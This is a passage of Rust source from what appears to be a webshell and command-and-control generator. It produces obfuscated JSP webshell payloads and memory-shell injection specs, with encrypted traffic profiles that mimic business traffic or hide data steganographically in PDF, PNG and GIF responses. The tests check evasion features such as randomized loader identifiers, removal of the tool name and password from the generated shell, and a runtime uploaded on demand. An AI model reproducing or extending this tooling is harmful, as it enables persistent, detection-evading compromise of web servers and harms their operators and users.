        (Vec::new(), Vec::new(), Vec::new())
    } else {
        let digest = ws_core::blockcipher::md5_hex(&key_bytes);
        let d = digest.as_bytes();
        let k = d[..16].to_vec();
        let v = d[16..32].to_vec();
        (
            if uses_aes128 { k.clone() } else { Vec::new() },
            if uses_aes256 { k } else { Vec::new() },
            if uses_aes256 { v } else { Vec::new() },
        )
    };
    let mut bind = bind_key.to_string();
    if bind.is_empty() {
        bind = DEFAULT_BIND_KEY.to_string();
    }
    let keys = ResolvedChainKeys {
        xor_key: normalize_xor_key(&key_bytes),
        rc4_key: key_bytes,
        aes128_key,
        aes256_key,
        aes256_iv,
        bind_key: bind,
    };
    let spec = EnvelopeSpec {
        request_channel_start: Vec::new(),
        request_channel_end: Vec::new(),
        response_body: CHANNEL_TOKEN.as_bytes().to_vec(),
        response_body_start: Vec::new(),
        response_body_end: Vec::new(),
        response_channel_start: Vec::new(),
        response_channel_end: Vec::new(),
        response_channel: ResponseChannelKind::Body,
        response_headers: Vec::new(),
        response_cookies: Vec::new(),
        response_code: 0,
    };
    let carrier = RequestCarrier {
        kind: RequestCarrierKind::RawBody,
        name: String::new(),
        template: CHANNEL_TOKEN.to_string(),
    };
    Ok(C2Inputs {
        req_steps,
        resp_steps,
        keys,
        spec,
        carrier,
    })
}

/// Build template variables for a payload bound to a `C2Profile`. Uses the shared
/// [`C2ProfileContext`] pipeline (same context as the client `ProfileCodec` /
/// `ProfileChannel`) for chain steps, carrier selection and key resolution.
pub(crate) fn build_profile_vars(
    profile: &C2Profile,
    user_key: &str,
    user_bind_key: &str,
    runtime_key: &str,
) -> Result<Vars> {
    let inp = build_profile_inputs(profile, user_key, user_bind_key)?;
    assemble_vars(
        &inp.req_steps,
        &inp.resp_steps,
        &inp.keys,
        &inp.spec,
        &inp.carrier,
        runtime_key,
    )
}

/// Build template variables for the simple raw-body mode (chains given directly).
pub(crate) fn build_simple_vars(
    req_chain: &str,
    resp_chain: &str,
    key: &str,
    bind_key: &str,
    runtime_key: &str,
) -> Result<Vars> {
    let inp = build_simple_inputs(req_chain, resp_chain, key, bind_key)?;
    assemble_vars(
        &inp.req_steps,
        &inp.resp_steps,
        &inp.keys,
        &inp.spec,
        &inp.carrier,
        runtime_key,
    )
}

/// Build the JSON specification consumed by the universal `ProfileMemshellFilter` class
/// (`MemshellModule.injectProfile`): request carrier, chain step order, resolved keys,
/// response channel/envelope templates and response code/headers/cookies. The injected
/// memory shell then speaks exactly the same traffic profile as the bound shell.
pub fn profile_memshell_spec(
    profile: &C2Profile,
    user_key: &str,
    user_bind_key: &str,
) -> Result<serde_json::Value> {
    use base64::Engine as _;
    let enc = |b: &[u8]| base64::engine::general_purpose::STANDARD.encode(b);

    let ctx = C2ProfileContext::new(std::sync::Arc::new(profile.clone()));
    let keys = ctx.resolve_keys(user_key, user_bind_key)?;
    let carrier = ctx.request_carrier()?;
    check_supported_steps(ctx.request_chain(), "request")?;
    check_supported_steps(ctx.response_chain(), "response")?;

    let req_steps: Vec<String> = ctx
        .request_chain()
        .iter()
        .rev()
        .filter(|s| !matches!(s, ChainStep::Raw))
        .map(|s| s.as_str().to_string())
        .collect();
    let resp_steps: Vec<String> = ctx
        .response_chain()
        .iter()
        .filter(|s| !matches!(s, ChainStep::Raw))
        .map(|s| s.as_str().to_string())
        .collect();

    let template = if carrier.template.is_empty() {
        CHANNEL_TOKEN.to_string()
    } else {
        carrier.template.clone()
    };
    let (carrier_pre, carrier_suf) = match carrier.kind {
        RequestCarrierKind::RawBody => {
            let (a, b) = split_bytes_token(template.as_bytes());
            (a, b)
        }
        _ => {
            let (a, b) = split_str_token(&template);
            (a.into_bytes(), b.into_bytes())
        }
    };
    let carrier_kind = match carrier.kind {
        RequestCarrierKind::RawBody => "raw",
        RequestCarrierKind::FormParam => "form",
        RequestCarrierKind::UrlParam => "url",
        RequestCarrierKind::QueryRaw => "query",
        RequestCarrierKind::Header => "header",
        RequestCarrierKind::Cookie => "cookie",
    };

    let token = CHANNEL_TOKEN.as_bytes();
    let (resp_prefix, resp_suffix) = match &profile.response_channel {
        ResponseChannelKind::Body => {
            let pos = find_sub(&profile.response_body, token).ok_or_else(|| {
                WsError::Generator(
                    "C2 profile responseBody must contain @@@CHANNEL for the body response channel"
                        .to_string(),
                )
            })?;
            let mut prefix = profile.response_body_start.clone();
            prefix.extend_from_slice(&profile.response_body[..pos]);
            let mut suffix = profile.response_body[pos + token.len()..].to_vec();
            suffix.extend_from_slice(&profile.response_body_end);
            (prefix, suffix)
        }
        _ => (Vec::new(), Vec::new()),
    };
    let (resp_channel, resp_name) = match &profile.response_channel {
        ResponseChannelKind::Body => ("body", String::new()),
        ResponseChannelKind::Header(name) => ("header", name.clone()),
        ResponseChannelKind::Cookie(name) => ("cookie", name.clone()),
    };
    let channel_header = match &profile.response_channel {
        ResponseChannelKind::Header(name) => Some(name.as_str()),
        _ => None,
    };
    let channel_cookie = match &profile.response_channel {
        ResponseChannelKind::Cookie(name) => Some(name.as_str()),
        _ => None,
    };
    let headers: Vec<serde_json::Value> = profile
        .response_headers
        .iter()
        .filter(|(k, v)| {
            !channel_header.is_some_and(|name| name.eq_ignore_ascii_case(k))
                && !v.contains(CHANNEL_TOKEN)
        })
        .map(|(k, v)| serde_json::json!([k, v]))
        .collect();
    let cookies: Vec<serde_json::Value> = profile
        .response_cookies
        .iter()
        .filter(|(k, v)| {
            !channel_cookie.is_some_and(|name| name.eq_ignore_ascii_case(k))
                && !v.contains(CHANNEL_TOKEN)
        })
        .map(|(k, v)| serde_json::json!([k, v]))
        .collect();

    Ok(serde_json::json!({
        "profile": profile.name,
        "carrierKind": carrier_kind,
        "carrierName": carrier.name,
        "carrierPreB64": enc(&carrier_pre),
        "carrierSufB64": enc(&carrier_suf),
        "reqStripStart": profile.request_channel_start.len(),
        "reqStripEnd": profile.request_channel_end.len(),
        "requestSteps": req_steps,
        "responseSteps": resp_steps,
        "keyXorB64": enc(&keys.xor_key),
        "keyRc4B64": enc(&keys.rc4_key),
        "keyAes128B64": enc(&keys.aes128_key),
        "keyAes256B64": enc(&keys.aes256_key),
        "keyAes256IvB64": enc(&keys.aes256_iv),
        "bindKey": keys.bind_key,
        "responseChannel": resp_channel,
        "responseName": resp_name,
        "responsePrefixB64": enc(&resp_prefix),
        "responseSuffixB64": enc(&resp_suffix),
        "responseWrapStartB64": enc(&profile.response_channel_start),
        "responseWrapEndB64": enc(&profile.response_channel_end),
        "headers": headers,
        "cookies": cookies,
        "responseCode": profile.response_code,
    }))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn step_snippets_exist_for_all_supported_steps() {
        for step in [
            "base64",
            "hex",
            "xor",
            "rc4",
            "url",
            "gzip",
            "json",
            "form",
            "datauri",
            "xml",
            "aes128",
            "aes256",
            "pngidat",
            "gifdata",
            "pdfstream",
        ] {
            let snip = load_step(step).unwrap_or_else(|e| panic!("missing snippet {step}: {e}"));
            assert!(
                !snip.encryption_call.is_empty() && !snip.decryption_call.is_empty(),
                "snippet {step} must define call methods"
            );
        }
    }

    #[test]
    fn jsp_payload_never_contains_wsnext_or_password_even_without_obfuscation() {
        let yaml = r#"name: pdfstream_stego
requestEncryptionChain: "aes128->hex"
responseDecryptionChain: "base64->pdfstream"
staticVars:
  aes128Key: "d2f6a8b4c0e91537"
request:
  requestMethod: POST
  requestHeaders:
    Content-Type: "application/json;charset=UTF-8"
  requestBody: '{"reportId":"RPT-1","digest":"@@@CHANNEL"}'
response:
  responseCode: 200
  responseBody: "@@@CHANNEL"
  responseHeaders:
    Content-Type: "application/pdf"
"#;
        let profile = C2Profile::parse("pdfstream_stego", yaml).unwrap();
        let vars = build_profile_vars(&profile, "689d8c242be5f6f0", "pass123456", "").unwrap();
        let tpl = "{{globalCode}}\n{{requestChannel}}\n{{requestDecryptionChain}}\n{{runtimeBootstrap}}\n{{responseEncryptionChain}}\n{{responseChannel}}";
        let rendered = crate::template::render_template(tpl, &vars);
        let lower = rendered.to_ascii_lowercase();
        assert!(
            !lower.contains("wsnext"),
            "rendered JSP must not contain wsnext"
        );
        assert!(
            !rendered.contains("pass123456"),
            "password must not appear in JSP"
        );
        assert!(
            rendered.contains("response.setContentType(\"application/pdf\")"),
            "pdf content type missing: {rendered}"
        );
        assert!(rendered.contains("pdfEncode") || rendered.contains("b64ToPdfStream"));
    }

    #[test]
    fn simple_vars_emit_compact_loader_and_channels() {
        let vars =
            build_simple_vars("xor", "xor", "689d8c242be5f6f0", "wsnext-bind-key!", "").unwrap();
        let req = vars.get("requestChannel").unwrap();
        assert!(req.contains("readAllBytes"));
        let dec = vars.get("requestDecryptionChain").unwrap();
        assert!(dec.contains("requestData = xor(requestData);"));
        let enc = vars.get("responseEncryptionChain").unwrap();
        assert!(enc.contains("responseData = xor(responseData);"));
        let global = vars.get("globalCode").unwrap();
        assert!(global.contains("public static byte[] xor(byte[] data)"));
        assert!(global.contains("extends ClassLoader"));
        // Persistent loader identifiers are randomized per generation.
        assert!(!global.contains("_WSNEXT_H"));
        assert!(!global.contains("LoaderLock"));
        assert!(!global.contains("class L extends"));
        assert!(global.contains("private static volatile java.lang.reflect.Method "));
        // Runtime dispatcher is uploaded on demand, not inlined into the JSP.
        assert!(!global.contains("class WsRuntime"));
        assert!(!global.contains("base64Encode(responseData)"));
        let boot = vars.get("runtimeBootstrap").unwrap();
        assert!(boot.contains("getClass().getClassLoader()"));
        assert!(boot.contains("responseData == null"));
        assert!(!boot.contains("0x57534E31"));
        assert!(!boot.contains("_WSNEXT_H"));
        assert!(!boot.contains("LoaderLock"));
        assert!(!boot.contains("application.getAttribute"));
        let global = vars.get("globalCode").unwrap();
        let magic = ws_traffic::payload_frame_magic("wsnext-bind-key!");
        let magic_check = format!(
            "(d[0] & 0xff) == 0x{:02x} && (d[1] & 0xff) == 0x{:02x} && (d[2] & 0xff) == 0x{:02x} && (d[3] & 0xff) == 0x{:02x}",
            magic[0], magic[1], magic[2], magic[3]
        );
        assert!(global.contains(&magic_check));
        assert!(!global.to_ascii_lowercase().contains("wsnext"));
        assert!(!global.contains("119,115,110,101,120,116"));
        assert!(global.contains("_ds(new int[]{"));
        assert!(global.contains("static class "));
        assert!(!global.contains("_wn"));
        assert!(!global.contains("class L extends"));
        // No embedded class bytes in the generated JSP.
        assert!(!boot.contains("runtimeBundle("));
        assert!(!boot.contains("_sb.append("));
        // Two generations must not share the same randomized identifier set.
        let vars2 =
            build_simple_vars("xor", "xor", "689d8c242be5f6f0", "wsnext-bind-key!", "").unwrap();
        assert_ne!(
            vars.get("globalCode").unwrap(),
            vars2.get("globalCode").unwrap()
        );
    }

    #[test]
    fn business_profiles_validate_and_generate() {
        for body in [
            include_str!("../../../assets/profiles/business/biz_oa_attachment_upload.yaml"),
            include_str!("../../../assets/profiles/business/biz_json_log_report.yaml"),
            include_str!("../../../assets/profiles/business/biz_login_aes_hex.yaml"),
            include_str!("../../../assets/profiles/business/biz_media_gif.yaml"),
            include_str!("../../../assets/profiles/business/biz_report_pdf.yaml"),
            include_str!("../../../assets/profiles/business/biz_openapi_order_json.yaml"),
            include_str!("../../../assets/profiles/business/biz_workbench_session_json.yaml"),
            include_str!("../../../assets/profiles/business/biz_soap_order_xml.yaml"),
        ] {
            let profile = C2Profile::parse("biz", body).expect("parse business profile");
            let vars =
                build_profile_vars(&profile, "", "", "rk").expect("generate business profile");
            let template = "{{globalCode}}\n{{requestChannel}}\n{{requestDecryptionChain}}\n{{runtimeBootstrap}}\n{{responseEncryptionChain}}\n{{responseChannel}}";
            let rendered = crate::template::render_template(template, &vars);
            assert!(crate::template::find_unresolved_placeholders(&rendered).is_empty());
            assert!(!vars.get("globalCode").unwrap().is_empty());
            assert!(!vars.get("requestChannel").unwrap().is_empty());
        }
    }

    #[test]
    fn stego_response_chains_emit_java_snippets() {
        for (chain, needle) in [
            ("base64->pngidat", "pngIdatChunk("),
            ("base64->gifdata", "gifEncode("),
            ("base64->pdfstream", "pdfEncode("),
        ] {
            let yaml = format!(
                concat!(
                    "name: s\n",
                    "staticVars:\n  xorKey: \"689d8c242be5f6f0\"\n",
                    "requestEncryptionChain: \"xor->gzip->base64->json\"\n",
                    "responseDecryptionChain: \"{}\"\n",
                    "request:\n  requestMethod: POST\n  requestBody: \"@@@CHANNEL\"\n",
                    "response:\n  responseCode: 200\n  responseBody: \"@@@CHANNEL\"\n"
                ),
                chain
            );
            let profile = C2Profile::parse("s", &yaml).unwrap();
            let vars = build_profile_vars(&profile, "", "", "rk").unwrap();
            let enc = vars.get("responseEncryptionChain").unwrap();
            assert!(
                enc.contains(needle),
                "chain {chain} missing {needle}: {enc}"
            );
            let global = vars.get("globalCode").unwrap();
            assert!(
                global.contains(needle.trim_end_matches('(')),
                "chain {chain} missing method in global code"
            );
        }
    }

    #[test]
    fn profile_vars_respect_channel_and_chain_order() {
        let yaml = concat!(
            "name: p\n",
            "staticVars:\n  xorKey: \"0123456789abcdef\"\n",
            "requestEncryptionChain: \"xor->gzip->base64->json\"\n",
            "responseDecryptionChain: \"xor->gzip->base64->json\"\n",
            "request:\n  requestMethod: POST\n  requestBody: \"@@@CHANNEL\"\n",
            "response:\n  responseCode: 200\n  responseBody: \"@@@CHANNEL\"\n"
        );
        let profile = C2Profile::parse("p", yaml).unwrap();
        let vars = build_profile_vars(&profile, "", "", "rk").unwrap();
        let dec = vars.get("requestDecryptionChain").unwrap();
        let json_pos = dec.find("jsonDecode").unwrap();
        let b64_pos = dec.find("base64Decode").unwrap();
        let gz_pos = dec.find("gzipDecode").unwrap();
        let xor_pos = dec.find("xor(").unwrap();
        assert!(json_pos < b64_pos && b64_pos < gz_pos && gz_pos < xor_pos);
        let enc = vars.get("responseEncryptionChain").unwrap();
        let xor_pos = enc.find("xor(").unwrap();
        let gz_pos = enc.find("gzipEncode").unwrap();
        let b64_pos = enc.find("base64Encode").unwrap();
        let json_pos = enc.find("jsonEncode").unwrap();
        assert!(xor_pos < gz_pos && gz_pos < b64_pos && b64_pos < json_pos);
        let global = vars.get("globalCode").unwrap();
        assert!(global.contains("jsonEscape("));
        assert!(!global.contains("stripAppends("));
    }

    #[test]
    fn form_and_header_channels_generate_extraction_code() {
        let form_yaml = concat!(
            "name: f\n",
            "staticVars:\n  xorKey: \"0123456789abcdef\"\n",
            "requestEncryptionChain: xor->base64\n",
            "responseDecryptionChain: xor\n",
            "request:\n  requestBodyEnum: FormParameters\n",
            "  requestFormParameters:\n    pass: \"@@@CHANNEL\"\n",
            "response:\n  responseCode: 200\n  responseBody: \"@@@CHANNEL\"\n"
        );
        let form = C2Profile::parse("f", form_yaml).unwrap();
        let vars = build_profile_vars(&form, "", "", "rk").unwrap();
        assert!(vars
            .get("requestChannel")
            .unwrap()
            .contains("request.getParameter(\"pass\")"));

        let header_yaml = concat!(
            "name: h\n",
            "staticVars:\n  xorKey: \"0123456789abcdef\"\n",
            "requestEncryptionChain: xor->hex\n",
            "responseDecryptionChain: base64\n",
            "request:\n  requestBody: \"fixed\"\n",
            "  requestHeaders:\n    X-Data: \"@@@CHANNEL\"\n",
            "response:\n  responseCode: 200\n  responseHeaders:\n    X-Result: \"@@@CHANNEL\"\n",
            "  responseBody: \"@@@CHANNEL\"\n"
        );
        let header = C2Profile::parse("h", header_yaml).unwrap();
        let vars = build_profile_vars(&header, "", "", "rk").unwrap();
        let req = vars.get("requestChannel").unwrap();
        assert!(req.contains("request.getHeader(\"X-Data\")"));
        let resp = vars.get("responseChannel").unwrap();
        assert!(resp.contains("response.setHeader(\"X-Result\""));
        assert!(!resp.contains("getOutputStream"));
    }

    #[test]
    fn profile_memshell_spec_carries_channel_chain_order_and_keys() {
        let yaml = concat!(
            "name: p\n",
            "requestEncryptionChain: \"xor->gzip->base64->json\"\n",
            "responseDecryptionChain: \"xor->gzip->base64->json\"\n",
            "request:\n  requestMethod: POST\n  requestBody: \"@@@CHANNEL\"\n",
            "response:\n  responseCode: 200\n  responseBody: \"@@@CHANNEL\"\n"
        );
        let profile = C2Profile::parse("p", yaml).unwrap();
        let spec =
            profile_memshell_spec(&profile, "689d8c242be5f6f0", "wsnext-bind-key!").expect("spec");
        assert_eq!(spec["carrierKind"], "raw");
        assert_eq!(
            spec["requestSteps"],
            serde_json::json!(["json", "base64", "gzip", "xor"])
        );
        assert_eq!(
            spec["responseSteps"],
            serde_json::json!(["xor", "gzip", "base64", "json"])
        );
        assert_eq!(spec["responseChannel"], "body");
        assert_eq!(spec["bindKey"], "wsnext-bind-key!");
        let xor_key = spec["keyXorB64"].as_str().unwrap();
        assert!(!xor_key.is_empty());

        let header_yaml = concat!(
            "name: h\n",
            "staticVars:\n  xorKey: \"0123456789abcdef\"\n",
            "requestEncryptionChain: xor->hex\n",
            "responseDecryptionChain: xor->hex\n",
            "request:\n  requestBody: \"fixed\"\n  requestHeaders:\n    X-Data: \"@@@CHANNEL\"\n",
            "response:\n  responseCode: 201\n  responseHeaders:\n    X-Result: \"@@@CHANNEL\"\n",
            "    X-Extra: \"ok\"\n",
            "  responseBody: \"ignored\"\n"
        );
        let header_profile = C2Profile::parse("h", header_yaml).unwrap();
        let header_spec = profile_memshell_spec(&header_profile, "", "").expect("header spec");
        assert_eq!(header_spec["carrierKind"], "header");
        assert_eq!(header_spec["carrierName"], "X-Data");
        assert_eq!(header_spec["responseChannel"], "header");
        assert_eq!(header_spec["responseName"], "X-Result");
        assert_eq!(header_spec["responseCode"], 201);
        assert_eq!(
            header_spec["headers"],
            serde_json::json!([["X-Extra", "ok"]])
        );
    }
}
